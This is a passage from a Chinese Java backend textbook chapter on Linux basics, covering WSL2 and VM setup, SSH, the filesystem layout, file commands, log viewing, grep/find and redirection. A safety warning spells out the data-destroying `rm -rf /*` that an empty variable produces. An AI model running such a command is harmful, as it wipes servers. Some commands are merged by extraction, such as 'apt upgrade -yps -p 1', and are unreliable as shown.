Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**PowerShell**

```
wsl --install -d Ubuntu-24.04
```

这条命令会启用 WSL 与虚拟机平台功能、下载 Ubuntu 24.04；提示重启就重启。第一次启动 Ubuntu 时会 要求创建 Linux 用户名和密码，输入密码时屏幕上**什么都不显示**，这是正常的，这个密码以后执行 `sudo` 时 要用。安装完成后确认版本：

**PowerShell**

```
wsl -l -v
```

示例输出（Windows 11）：

```
  NAME            STATE           VERSION
* Ubuntu-24.04    Running         2
```

`VERSION` 必须是 2；如果是 1，执行 `wsl --set-version Ubuntu-24.04 2` 。以后从开始菜单打开“Ubuntu 24.04”，或在任意终端输入 `wsl` 即可进入。进去之后先更新软件包索引并升级已安装的软件，再确认 1 号 进程是 systemd（50.12 节托管应用需要它）：

**Shell**

```
sudo apt update && sudo apt upgrade -yps -p 1 -o comm=
```

输出 `systemd` 就没问题。如果输出的是 `init` ，用 `sudo nano /etc/wsl.conf` 写入下面两行，然后在 PowerShell 中执行 `wsl --shutdown` ，再重新打开 Ubuntu：

`/etc/wsl.conf` **INI** `[boot]`

```
systemd=true
```

WSL2 与 Windows 之间的两条通道要记住：在 Linux 里，Windows 的 C 盘挂载在 `/mnt/c` ，例如 `cp` `/mnt/c/Users/you/minimall/target/minimall-0.0.1-SNAPSHOT.jar ~/` 就把 jar 拷了进来；在 Windows 资源 管理器里， `\\wsl.localhost\Ubuntu-24.04\home\`你的用户名 就是 Linux 的家目录。网络方面，默认的 NAT 模式下，WSL2 里监听 8080 的应用可以在 Windows 浏览器中用 `http://localhost:8080` 访问；但反过 来，**在 WSL2 里** `localhost` **指的是 WSL2 自己**，装在 Windows 上的 MySQL 并不在 `localhost:3306` （50.17.6 节会遇到）。

**常见错误** **在 /mnt/c 下做本章练习** **错误做法**： `cd /mnt/c/Users/you/Desktop` 后在那里练习权限、部署应用。

**后果**： `/mnt/c` 是挂载进来的 Windows 文件系统， `chmod` 改不动它的权限（显示的权限也和真实 Linux 不同），读写速度比 Linux 文件系统慢得多，Windows 编辑器保存的脚本还可能带着 CRLF 换行符 （练习 50-13）。

**正确做法**：练习和部署目录一律放在 Linux 自己的文件系统里（ ~ 、 `/opt` ），只把 `/mnt/c` 当作“从 Windows 拷文件进来”的通道。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.2.3 虚拟机与云服务器 SHOULD KNOW

**虚拟机**：安装 VirtualBox、VMware Workstation 或启用 Hyper-V，用 Ubuntu Server 24.04 的 ISO 安 装，安装过程中勾选 **Install OpenSSH server**。网卡建议配两块：一块 NAT（让虚拟机能上网），一块仅 主机（Host-only）网络（让宿主机通过固定地址如 `192.168.56.10` 访问虚拟机）。做危险实验前先拍一个快 照，弄坏了一键恢复。

**云服务器**：在阿里云 ECS、腾讯云 CVM 或 AWS EC2 上选择 Ubuntu 24.04 镜像，Java 应用加 MySQL 至 少需要 2 vCPU、4 GB 内存才比较从容。创建时选择**密钥对登录**；**安全组**（云平台层面的防火墙，第 2.10.3 节）只放行 22 端口，测试 8080 时只对自己的 IP 临时放行。正式上线的加固在第 52 章。

### 50.2.4 用 SSH 连接服务器 MUST KNOW

**SSH（Secure Shell，安全外壳协议）** 是加密的远程登录协议，默认端口 22。服务器上运行的是服务端 `sshd` ，你电脑上用的是客户端 `ssh` ，Windows 10 以上、macOS、Linux 都自带客户端：

**Shell**

` ssh deploy@192.168.56.10           `_# 以_`  deploy  `_用户登录这台主机_ ` ssh -p 2222 deploy@203.0.113.10    `` # SSH  `_不在_`  22  `_端口时，用_`  -p  `_指定端口_

第一次连接某台服务器时会看到下面的提示。示例输出（OpenSSH 客户端，指纹已截断）：

```
The authenticity of host '192.168.56.10 (192.168.56.10)' can't be established.ED25519 key fingerprint is SHA256:Hn7lQ4J1c6V0p2...
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.56.10' (ED25519) to the list of known hosts.deploy@192.168.56.10's password:
```

这是在核对**服务器的身份**：每台服务器有一对主机密钥，指纹相当于它的“身份证号”。输入 `yes` 后，指纹 被记进你本机的 `~/.ssh/known_hosts` ，以后每次连接都会比对。如果有一天看到 `WARNING: REMOTE HOST` `IDENTIFICATION HAS CHANGED!` ，要么服务器重装过，要么有人在冒充它，**先问清楚再连**。登录成功后提示符 变成 `deploy@minimall-dev:~$` ，输入 `exit` 或按 Ctrl+D 退出。密码登录只是临时方案，50.14 节改用密钥 登录。

**重要说明** **关于本章的命令输出** 标注“运行结果”的输出，是笔者在 Windows 11 的 Git Bash 中对真实运行的精简版 MiniMall 执行 得到的：Git Bash 自带的 GNU grep、sed、gawk、findutils、tar、curl、OpenSSH 与 Linux 上的行 为一致。实测时应用监听 18050 端口、JVM 时区为 UTC，粘贴时端口统一改写为正文使用的 8080。 标注“示例输出（Ubuntu 24.04）”的是 `systemctl` 、 `journalctl` 、 `ss` 、 `ps` 、 `top` 、 `apt` 等 Linux 专有命令，按 man 手册与官方文档的语义整理，PID、时间、内存等数字在你的机器上会不同。本章的 精简版 MiniMall、部署脚本与 systemd 单元文件见 配套源码/章节示例`/ch50-linux-deploy/` 。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.3 Shell 与终端 MUST KNOW

### 50.3.1 提示符与命令结构 MUST KNOW

### 第 3.3.1 节区分过终端（显示文字的窗口）和 Shell（解释命令的程序）。Ubuntu 默认的 Shell 是 bash，提 示符 `deploy@minimall-dev:/opt/minimall$` 依次表示用户名、主机名、当前目录，末尾的 $ 表示普通用 户，root 用户显示 # 。一条命令的结构是“命令 + 选项 + 参数”：

**Shell**

` ls -l -a /opt/minimall       `_# 命令_`  ls `_，选项_`  -l  `_与_`  -a `_，参数_`  /opt/minimall ` ` ls -la /opt/minimall         `_# 单字母选项可以合并_

` ls --all --human-readable    `_# 长选项以两个短横线开头，不能合并_ ` tail -n 100 app.log          `_# 有的选项要带值：_` -n 100  `_表示最后_`  100  `_行_

### 三条规则：区分大小写（ `ls` 不能写成 `LS` ， `App.log` 和 `app.log` 是两个文件）；空格分隔参数，路径里有

### 空格要加引号；单独的 `--` 表示“选项到此为止”，例如 `rm -- -bad-name` 能删除以短横线开头的文件。

### 50.3.2 遇到不会的命令：man 与 --help MUST KNOW

### 命令`  --help ` 打印简短用法，内容多时接上 `| less` 翻页； ` man  `命令 打开完整手册，空格翻页、 /关键字 搜

### 索、 `q` 退出。手册分章节， `man 1` 是用户命令， `man 5` 是文件格式， `man 8` 是管理命令，例如 `man 5` `crontab` 讲 crontab 文件的写法， `man crontab` 讲命令本身。 `cd` 、 `export` 这类内建命令（builtin） 是 Shell 自己实现的，没有独立的程序文件，查它们用 `help cd` ；用 `type` 可以判断一个命令是什么：

**Shell**

```
type cd
```

### 运行结果：

```
cd is a shell builtin
```

### 50.3.3 让你快十倍的按键 MUST KNOW

| **按键或写法** | **作用** |
| --- | --- |
| Tab | 补全命令名和路径；按两次列出所有候选 |
| 上、下方向键 | 翻出之前执行过的命令 |
| Ctrl+R | 在历史中反向搜索，输入 `systemctl` 就能找回上次那条长命令 |
| `history | grep java` | 在全部历史中查找含 java 的命令 |
| `!!` 、 `sudo !!` | 重复上一条命令；忘了加 sudo 时用后者补上 |
| Ctrl+C | 中断前台正在运行的程序 |
| Ctrl+D | 输入结束；在空提示符下按会退出当前 Shell（SSH 会断开） |
| Ctrl+L | 清屏，等同 `clear` |
| Ctrl+A、Ctrl+E | 光标跳到行首、行尾 |
| Ctrl+U、Ctrl+W | 删除光标前的整行、删除前一个单词 |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **按键或写法** | **作用** |
| --- | --- |
| Ctrl+Z | 把前台程序暂停并放到后台（50.10.5 节） |

**常见错误** **在终端里用 Ctrl+C 复制**

**错误做法**：习惯性地按 Ctrl+C 复制屏幕上的日志。

**后果**：在终端里，没有选中文字时 Ctrl+C 是向前台程序发送中断信号，正在前台运行的 `java -jar` 会 被直接停掉。

**正确做法**：Windows Terminal 中先用鼠标选中文字再按 Ctrl+C（或按 Ctrl+Shift+C）；多数 Linux 桌面终端用 Ctrl+Shift+C 复制、Ctrl+Shift+V 粘贴。

### 50.4 文件系统层次 MUST KNOW

Linux 只有**一棵目录树**，从根目录 / 开始，没有 C 盘、D 盘的概念；新加的硬盘会被**挂载（mount）** 到树 上的某个目录（例如 `/data` ）。Linux 还有一句名言“一切皆文件”：硬盘是 `/dev/sda` ，进程的信息在 `/proc/<PID>/` 下面，都可以像文件一样读。各目录的用途由**文件系统层次标准（Filesystem Hierarchy** **Standard，FHS）** 约定：

/ 根目录

/etc /var /opt /usr /home 配置文件 经常变化的数据 自行部署的应用 系统程序与库 用户家目录

/etc/systemd/system /var/log /opt/minimall /usr/lib/jvm /home/deploy minimall.service 系统与服务日志 jar 与应用日志 JDK 安装位置 部署用户的文件

图中只画出了后端开发最常打交道的几个位置，下表补充了其他目录：

| **目录** | **存放什么** | **后端开发者什么时候去** |
| --- | --- | --- |
| `/etc` | 配置文件，全是纯文本 | 写 systemd 单元文件、改 MySQL 或 Nginx 配置 |
| `/var/log` | 系统与服务的日志 | `syslog` 、 `auth.log` （SSH 登录记录）、 `nginx/` |
| `/var/lib` | 各种服务的数据 | MySQL 的数据文件在 `/var/lib/mysql` |
| `/opt` | 第三方或自己部署的应用 | 本章的 `/opt/minimall` |
| `/usr/bin` 、 `/usr/lib` | 包管理器安装的程序与库 | `which java` 得到 `/usr/bin/java` |
| `/home/`用户名 | 用户自己的文件， ~ 就指向它 | 上传的 jar 先放在这里 |
| `/root` | root 用户的家目录 | 普通用户无权进入 |
| `/tmp` | 临时文件，重启后可能被清空 | 别把要保留的东西放这里； `jps` 依赖的 `hsperfdata_`用户名 目录在这里 |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **目录** | **存放什么** | **后端开发者什么时候去** |
| --- | --- | --- |
| `/proc` | 内核以文件形式提供的进程与系统信息 | `/proc/meminfo` 、 `/proc/<PID>/status` |

路径的写法第 3.3.2 节讲过：以 / 开头的是**绝对路径**，否则是相对于当前目录的**相对路径**； ~ 是家目录， . 是当前目录， `..` 是上一级目录。

**Shell**

` cd /opt/minimall     `_# 绝对路径_ `pwd` _# 打印当前目录：_`/opt/minimall`

` cd logs              `_# 相对路径，进入_`  /opt/minimall/logs ` ` cd ..                `_# 回到上一级_`  /opt/minimall `

`cd` ~ _# 回到家目录_`  /home/deploy `_；只输入_`  cd  `_效果相同_ `cd` - _# 回到上一次所在的目录_`  /opt/minimall `

**开发者思维** **应用为什么放在 /opt/minimall，而不是 /home/deploy？** `/home/deploy` 属于“部署的这个人”，人会离职，账号会被删除；应用属于“这台服务器的职责”，应 该放在与具体某个人无关的位置。按 FHS 的约定，自行部署的软件放 `/opt` ，配置放 `/etc` ，经常变化 的数据放 `/var` 。大家都遵守约定，任何同事登录这台服务器都知道去哪里找 jar、配置和日志，权限、 备份和磁盘规划也因此清晰。

### 50.5 文件与目录 MUST KNOW

### 50.5.1 pwd、ls、cd MUST KNOW

`pwd` 打印当前目录， `cd` 切换目录， `ls` 列出目录内容。 `ls` 最常用的组合是 `ls -la` ： `-l` 长格式， `-a` 包含 以 . 开头的隐藏文件。示例输出（Ubuntu 24.04）：

```
deploy@minimall-dev:/opt/minimall$ ls -latotal 32
drwxr-xr-x 8 root     root     4096 Nov  2 10:15 .drwxr-xr-x 3 root     root     4096 Nov  2 09:58 ..
drwxr-xr-x 2 root     root     4096 Nov  2 10:15 appdrwxr-x--- 2 minimall minimall 4096 Nov  2 10:15 backup
drwxr-xr-x 2 root     root     4096 Nov  2 10:15 bindrwxr-x--- 2 root     minimall 4096 Nov  2 10:15 config
drwxr-x--- 2 minimall minimall 4096 Nov  2 10:21 logs
drwxr-xr-x 2 root     root     4096 Nov  2 10:15 releases
```

从左到右依次是：文件类型与权限（ `d` 表示目录，权限在 50.9 节详解）、硬链接数、**属主（owner）**、**属组** **（group）**、大小（字节）、最后修改时间、名字。 . 是当前目录本身， `..` 是上一级。注意这里只有 `logs` 和 `backup` 属于运行应用的 minimall 用户，其余都属于 root，原因在 50.9.4 节。几个常用选项： `-h` 把大 小显示成 `29M` 这样的人类可读格式； `-t` 按修改时间排序，最新的在前； `-r` 反转顺序。 `ls -lht logs/ |` `head` 就是“看看最近写入的是哪几个日志文件”。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

## 50.5.2 mkdir、touch、cp、mv MUST KNOW

### mkdir -p 一次创建多级目录，目录已存在也不报错；配合 bash 的花括号展开（brace expansion），一条 命令就能建好一套目录：

**Shell**

mkdir -p minimall/{app,config,logs,releases} ls -C minimall

### 运行结果：

app config logs releases

### touch a.txt 在文件不存在时创建空文件，存在时只更新它的修改时间。 cp 复制、 mv 移动或重命名：

**Shell**

cp application-prod.yml application-prod.yml.bak _# 改配置前先备份，这是好习惯_ cp -r minimall minimall-backup _# 复制目录必须加 -r_

cp -p minimall.jar /tmp/ _# -p 保留权限、属主和修改时间_ mv minimall.jar releases/ _# 移动到目录中_

mv app.log app-old.log _# 同一目录内“移动”就是重命名_

### 复制目录忘了 -r （ cp minimall minimall-backup ）时，运行结果：

cp: -r not specified; omitting directory 'minimall'

### cp 和 mv 遇到同名文件会直接覆盖，不做任何提示。不确定时加 -i （覆盖前询问）或 -n （已存在就不覆

### 盖）。

## 50.5.3 rm：没有回收站的删除 MUST KNOW

### rm a.txt 删除文件， rm -r 目录 递归删除目录及其中的一切， -f 表示“不询问、文件不存在也不报 错”， -i 表示逐个确认。对一个刚复制出来的目录执行 rm -ri minimall-copy ，每一步都要回答 y ，运行 结果（每个问号后笔者都输入了 y）：

rm: descend into directory 'minimall-copy'? rm: remove directory 'minimall-copy/app'?

rm: descend into directory 'minimall-copy/config'? rm: remove regular empty file 'minimall-copy/config/application-prod.yml'?

rm: remove directory 'minimall-copy/config'? ...

rm: remove directory 'minimall-copy'?

### 警告 rm -rf 与空变量：一秒钟的生产事故

### 第 3.3.3 节说过，命令行删除不经过回收站。在服务器上还要再加一条：脚本里永远不要写 rm -rf $DIR/\* 这种依赖变量的删除。如果 DIR 因为拼写错误或没有赋值而为空，这条命令就变成 rm -rf /\* 。

### 防御写法有三条：变量一律加双引号；用 ${DIR:?} 让变量为空时脚本直接报错退出，例如 rm -rf

### "${APP\_HOME:?}/releases/old" ；删除前先用 ls 或 find ... -print 看一眼会删掉什么。手动操作 时，执行 rm -r 之前先 pwd 确认自己站在哪里。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.5.4 ln -s：符号链接 SHOULD KNOW

**符号链接（Symbolic Link，软链接）** 是一个“指向另一个路径的快捷方式”。部署中最经典的用法是让 `app/minimall.jar` 指向 `releases/` 中的某个具体版本：发布新版本时只需要把链接改指向新文件，回滚时再 指回旧文件，systemd 的配置永远不用改（50.16.3 节的部署脚本就这么做）。

**Shell**

```
cd /opt/minimall
sudo ln -sfn /opt/minimall/releases/minimall-20261102-101500.jar app/minimall.jar
ls -l app
```

示例输出（Ubuntu 24.04，长行已折行）：

```
lrwxrwxrwx 1 root root 51 Nov  2 10:15 minimall.jar ->    /opt/minimall/releases/minimall-20261102-101500.jar
```

开头的 `l` 表示链接， `->` 后面是它指向的目标，大小 51 正好是目标路径的字符数。 `-s` 创建符号链接， `-f` 覆盖已存在的同名链接， `-n` 在链接指向目录时把它当作普通文件替换（养成三个一起写的习惯）。 `readlink` `-f app/minimall.jar` 能打印链接最终指向的真实文件。符号链接本身的 `rwx` 不起作用，访问时检查的是目 标文件的权限。

不带 `-s` 的 `ln a b` 创建的是**硬链接（Hard Link）**：两个名字指向磁盘上同一份数据（同一个 inode），删 除其中一个名字，数据仍然存在，直到最后一个名字被删除。硬链接不能跨文件系统、不能指向目录，部署中 很少用。

**重要说明** **在 Git Bash 里试不出符号链接** 如果你在 Windows 的 Git Bash 中执行 `ln -s` ，会发现它默认复制了一份文件，而不是创建链接：这 是 Windows 文件系统权限的限制，笔者实测时也是如此。符号链接相关的练习请在 WSL2 或虚拟机中 完成。

### 50.6 查看文件 MUST KNOW

### 50.6.1 cat、less、head、tail、wc MUST KNOW

| **命令** | **用途** | **常用写法** |
| --- | --- | --- |
| `cat` | 一次输出整个文件，适合几十行的小文件 | `cat -n` 带行号； `cat -A` 显示不可见字符 |
| `less` | 分页查看，适合任何大小的文件 | `less +F app.log` 、 `less -S` （长行不折行） |
| `head` | 看开头 | `head -n 20 app.log` |
| `tail` | 看结尾 | `tail -n 200 app.log` |
| `wc` | 计数 | `wc -l` 行数， `wc -c` 字节数 |

以精简版 MiniMall 的 Tomcat 访问日志为例（每行依次是客户端 IP、时间、请求行、状态码、响应字节数、 处理耗时毫秒，第 50.7.4 节会用 `awk` 分析它）：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**Shell**

cd /opt/minimall wc -l logs/minimall.log logs/access\_log.2026-11-02.log

head -n 3 logs/access\_log.2026-11-02.log

### 运行结果：

 249 logs/minimall.log 35 logs/access\_log.2026-11-02.log

 284 total 127.0.0.1 \[02/Nov/2026:01:27:06 +0000\] "GET /actuator/health HTTP/1.1" 200 25 273

127.0.0.1 \[02/Nov/2026:01:27:12 +0000\] "GET /actuator/health HTTP/1.1" 200 25 23 127.0.0.1 \[02/Nov/2026:01:27:12 +0000\] "GET /api/products/1 HTTP/1.1" 200 145 38

### 注意时间是 +0000 ：服务器和 JVM 按本书约定使用 UTC，比北京时间晚 8 小时。用户说“上午 9 点 28 分

### 下单报错”，你要找的是日志里的 01:28 。

### less 打开文件后用下面这些按键，退出按 q ：

| **按键** | **作用** |
| --- | --- |
| 空格、 b | 向下、向上翻一页 |
| g 、 G | 跳到开头、结尾 |
| /ERROR 、 ?ERROR | 向下、向上搜索； n 下一个， N 上一个 |
| F | 跟随模式，像 tail -f 一样等待新内容；按 Ctrl+C 回到浏览模式 |
| -N | 切换显示行号 |

### cat -A 会把 Tab 显示成 ^I 、Windows 换行符的 \\r 显示成 ^M 、行尾显示成 $ ，排查“配置文件看起来

### 没问题却解析失败”时非常有用（50.17.6 节的故障 3）。

## 50.6.2 tail -f：实时盯日志 MUST KNOW

### tail -f 先打印最后 10 行，然后不退出，文件一有新内容就立刻显示，按 Ctrl+C 停止。它经常和 grep 组 合，只盯警告和错误：

**Shell**

tail -n 0 -f logs/minimall.log \| grep --line-buffered -E "WARN\|ERROR"

### -n 0 表示不打印旧内容，只看从现在开始的新日志； --line-buffered 让 grep 每匹配一行就立即输出，否 则它会攒满一块缓冲区才输出，你会误以为“没有错误”。笔者在一个窗口运行这条命令，在另一个窗口调用 接口，捕获到的运行结果节选（长行已折行）：

2026-11-02T01:27:59.608Z ERROR 69768 --- \[minimall\] \[http-nio-8080-exec-8\] c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/products/4

2026-11-02T01:27:59.728Z WARN 69768 --- \[minimall\] \[http-nio-8080-exec-10\] c.e.m.exception.GlobalExceptionHandler : business error, code=INSUFFICIENT\_STOCK, path=/api/orders, message=库存不足：productId=5, quantity=10

### 还有一个大写的 tail -F ：日志滚动（rotation） 时，旧文件被改名、新文件被创建， -f 会继续盯着已经 改名的旧文件， -F 则会按文件名重新打开新文件。Spring Boot 默认在日志文件达到 10 MB 时滚动（旧内

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

容压缩成 `minimall.log.2026-11-02.0.gz` 这样的文件，默认保留 7 天），长时间盯日志时用 `-F` 更可靠。

**最佳实践** **看日志的三步**

1. **先看最近的**： `tail -n 200 logs/minimall.log` ，大部分问题就在最后几屏。
2. **再按关键字筛**： `grep -n ERROR` 、 `grep -A 30 "`订单号" ，从海量日志中定位到具体行号（50.7

节）。

3. **最后用** `less` **看上下文**： `less +12345g logs/minimall.log` 直接跳到第 12345 行，前后翻看。

不要用 `cat` 或 `vim` 直接打开几个 GB 的日志：前者会刷屏几分钟，后者会把整个文件读进内存，可能

把服务器本来就紧张的内存吃光。 `less` 按需读取，打开再大的文件都很快。

### 50.7 搜索与文本处理 MUST KNOW

服务器上没有 IDE 的“全局搜索”，也没有 Excel。从几百 MB 的日志里找出一次报错、统计哪个接口最 慢，靠的是本节这几样工具。它们单独都很简单，用管道组合起来就非常强大。

### 50.7.1 grep：在文本中找行 MUST KNOW

` grep  `模式 文件 输出文件中**包含**该模式的每一行。下面这些选项要做到不查资料就能用：

| **选项** | **作用** | **例子** |
| --- | --- | --- |
| `-i` | 忽略大小写 | `grep -i "hikaripool" app.log` |
| `-n` | 显示行号 | `grep -n ERROR app.log` |
| `-c` | 只输出匹配的行数 | `grep -c ERROR app.log` |
| `-v` | 反向：输出**不**匹配的行 | `grep -v DEBUG app.log` |
| `-r` | 递归搜索目录 | `grep -rn "jdbc:mysql" src/` |
| `-l` | 只列出包含匹配的文件名 | `grep -rl "logs" src/main/resources/` |
| `-A n` 、 `-B n` 、 `-C n` | 同时输出匹配行之后、之前、前后各 n 行 | `grep -A 30 ERROR app.log` |
| `-E` | 扩展正则，可以用 \| 、 + 、 `()` | `grep -E "WARN|ERROR" app.log` |
| `-o` | 只输出匹配到的部分，而不是整行 | `grep -o "code=[A-Z_]*" app.log` |
| `-w` | 按整个单词匹配 | `grep -w 404 access.log` |

以精简版 MiniMall 一次真实运行的日志为例。先数一数有几个错误、它们在第几行：

**Shell**

```
cd /opt/minimall
grep -c ERROR logs/minimall.log
grep -n ERROR logs/minimall.log
```

运行结果（长行已折行）：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

 c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/products/4 103:2026-11-02T01:28:00.280Z ERROR 69768 --- \[minimall\] \[http-nio-8080-exec-7\]

 c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/products/9 177:2026-11-02T01:28:48.258Z ERROR 69768 --- \[minimall\] \[http-nio-8080-exec-1\]

 c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/products/4

### 三个错误相隔都是 74 行，因为每个 ERROR 后面跟着一整段异常堆栈。只看 ERROR 这一行不知道原因，用 -A 把后面几行一起带出来：

**Shell**

grep -A 3 ERROR logs/minimall.log \| head -n 4

### 运行结果（长行已折行）：

2026-11-02T01:27:59.608Z ERROR 69768 --- \[minimall\] \[http-nio-8080-exec-8\] c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/products/4

java.lang.NullPointerException: Cannot invoke "String.length()" because "description" is null at com.example.minimall.service.ProductService.toResponse(ProductService.java:38) ~\[!/:0.0.1-SNAPSHOT\]

根因一目了然： ProductService.java 第 38 行对 description 调用了 length() ，而商品 4 和 9 的描述在 数据库里是 NULL 。这正是线上排错的基本动作： **grep 定位 → -A 看堆栈 → 找到自己代码的第一行 at** **com.example...** （第 3.7.2 节读堆栈的方法）。修复这个缺陷是练习 50-17 的一部分。再看看业务告警的分 布：

**Shell**

grep -E "WARN\|ERROR" logs/minimall.log \| wc -l grep -o "code=\[A-Z\_\]\*" logs/minimall.log \| sort \| uniq -c \| sort -rn

### 运行结果：

12 3 code=INSUFFICIENT\_STOCK

 2 code=PRODUCT\_NOT\_FOUND 1 code=PRODUCT\_OFF\_SALE

### 12 行警告和错误中，库存不足 3 次、商品不存在 2 次、商品已下架 1 次。 grep -o 只取出 code=... 这一

### 段，后面的 sort \| uniq -c \| sort -rn 是统计“每种值出现几次并按次数排序”的固定套路，50.7.4 节解 释。 -r 在目录中递归搜索，排查“这个配置到底写在哪个文件里”时最常用：

**Shell**

grep -rn "jdbc:mysql" src/

### 运行结果（长行已折行）：

src/main/resources/application.yml:6: url: ${DB\_URL:jdbc:mysql://localhost:3306/minimall ?serverTimezone=UTC&characterEncoding=utf8}

## 50.7.2 find：按名字、类型、时间、大小找文件 MUST KNOW

### grep 找的是文件里面的内容， find 找的是文件本身。基本形式是 find 起始目录 条件... ：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **条件** | **含义** | **例子** |
| --- | --- | --- |
| -name | 按文件名匹配，支持通配符（要加引号） | -name "\*.gz" |
| -type | f 普通文件， d 目录， l 符号链接 | -type f |
| -mtime | 修改时间： +30 超过 30 天， -7 7 天以内 | -mtime +30 |
| -size | 大小： +50M 大于 50 MB； - 表示小于，但大小先按单位向上取整，所以 -1k 只匹配空文件 | -size +50M |
| -delete 、 -exec | 对找到的文件执行删除或任意命令 | -exec ls -lh {}\\; |

### 先造一些练习文件， touch -d 可以把修改时间设成过去， truncate -s 能生成指定大小的文件：

**Shell**

mkdir -p ~/find-lab/logs && cd ~/find-lab touch -d "35 days ago" logs/minimall.log.2026-09-28.0.gz

touch -d "12 days ago" logs/minimall.log.2026-10-21.0.gz touch -d "2 days ago" logs/minimall.log.2026-10-31.0.gz

touch logs/minimall.log truncate -s 60M logs/java\_pid4321.hprof _# 模拟一个 60 MB 的堆转储文件_

find . -name "\*.gz" find logs -name "\*.gz" -mtime +30

find . -type f -size +50M

### 运行结果：

./logs/minimall.log.2026-09-28.0.gz ./logs/minimall.log.2026-10-21.0.gz

./logs/minimall.log.2026-10-31.0.gz logs/minimall.log.2026-09-28.0.gz

./logs/java\_pid4321.hprof

### 清理旧日志的标准写法是 find logs -name "\*.gz" -mtime +30 -delete 。先把 -delete 换成 -print 跑一 遍，确认列出的正是你想删的文件，再真正删除；也可以两个一起写，边删边打印：

**Shell**

find logs -name "\*.gz" -mtime +30 -print -delete

### 运行结果：

logs/minimall.log.2026-09-28.0.gz

### -mtime +30 的含义是“修改时间距今超过 30 个完整的 24 小时”，所以 35 天前的文件被找到，12 天前的 没有。注意 -delete 要写在所有条件之后：写成 find logs -delete -name "\*.gz" ，会先删掉 logs 下的一 切。

## 50.7.3 管道与重定向 MUST KNOW

### 每个进程启动时都有三个打开的“数据通道”，用编号（文件描述符，File Descriptor）表示：0 号标准输 入（stdin），默认来自键盘；1 号标准输出（stdout），默认显示在终端；2 号标准错误（stderr），默认 也显示在终端。重定向就是改变这几个通道的去向：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **写法** | **含义** |
| --- | --- |
| `cmd > file` | stdout 写入文件（覆盖原内容） |
| `cmd >> file` | stdout 追加到文件末尾 |
| `cmd 2> file` | stderr 写入文件 |
| `cmd > file 2>&1` | stdout 写入文件，再让 stderr 指向 stdout 当前的去处：两者都进文件 |
| `cmd 2>/dev/null` | 丢弃错误信息； `/dev/null` 是一个“黑洞”文件 |
| `cmd < file` | 从文件读取 stdin |
| `cmd1 | cmd2` | **管道（Pipe）**：cmd1 的 stdout 直接成为 cmd2 的 stdin |
| `cmd | tee -a file` | 既显示在屏幕上，又追加到文件 |

用一个存在的目录和一个不存在的名字做实验，最能看清 stdout 与 stderr 的区别：

**Shell**

` ls minimall nosuch > out.txt             `_# 只重定向了_`  stdout ` ` ls minimall nosuch > out.txt 2>&1        `` # stdout  `_和_`  stderr  `_都进文件_

` ls minimall nosuch 2>&1 > out.txt        `_# 顺序写反了_

运行结果（依次是三条命令在屏幕上的输出）：

```
ls: cannot access 'nosuch': No such file or directory
ls: cannot access 'nosuch': No such file or directory
```

第一条：目录列表进了 `out.txt` ，错误信息仍然出现在屏幕上，因为它走的是 stderr。第二条：屏幕上什么

也没有，两者都进了文件。第三条：错误又回到了屏幕上。

**深入原理** **为什么 2\>&1 必须写在后面**

Shell **从左到右**依次处理重定向， `2>&1` 的意思是“让 2 号描述符指向 1 号描述符**此刻**指向的地方”，它 复制的是当时的去向，而不是建立永久绑定。

- `> out.txt 2>&1` ：先让 1 指向文件，再让 2 指向 1 此刻的去向，也就是文件。两者都进文件。
- `2>&1 > out.txt` ：先让 2 指向 1 此刻的去向，也就是终端；再让 1 改指向文件。结果 stdout 进文 件，stderr 留在终端。

这条规则直接影响 Java 应用：JVM 启动失败时的很多报错（例如 50.17.6 节的 `UnsupportedClassVersionError` 、 `Unable to access jarfile` ）写在 stderr 上。 `nohup java -jar` `app.jar > console.log &` 漏掉 `2>&1` ，在 cron、CI 这类标准错误不是终端的环境中，这些最关键的信 息就不会进日志文件（在交互式终端里 nohup 会顺手把 stderr 并入 stdout，练习 50-9 的解答有说 明）。bash 还提供简写 `&> file` ，效果等同 `> file 2>&1` 。

管道让多个小程序像流水线一样协作，前一个的输出就是后一个的输入，所有程序**同时运行**，数据边产生边处 理，所以处理几个 GB 的日志也不需要把它整个读进内存：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**grep -o** 每行一个错误码 **sort** 已排序的行 **uniq -c** 次数 + 值 从日志中只取出 code=XXX 排序，相同的值挨在一起 合并相邻的重复行并计数

**sort -rn** 按次数从大到小

## 50.7.4 awk、sed、sort、uniq、cut SHOULD KNOW

**awk** 擅长处理“按列组织”的文本。它逐行读取输入，默认按空白把一行切成若干字段， $1 是第一列， $NF 是最后一列， NR 是当前行号；程序的形式是 条件 { 动作 } ， END { } 在全部读完后执行一次。 访问日志每行形如 127.0.0.1 \[02/Nov/2026:01:27:12 +0000\] "GET /api/products/1 HTTP/1.1" 200 145 38 ，按空白切分后，状态码是 $7 ，耗时（毫秒）是 $9 。下面四个分析是线上最常做的：

**Shell**

cd /opt/minimall LOG=logs/access\_log.2026-11-02.log

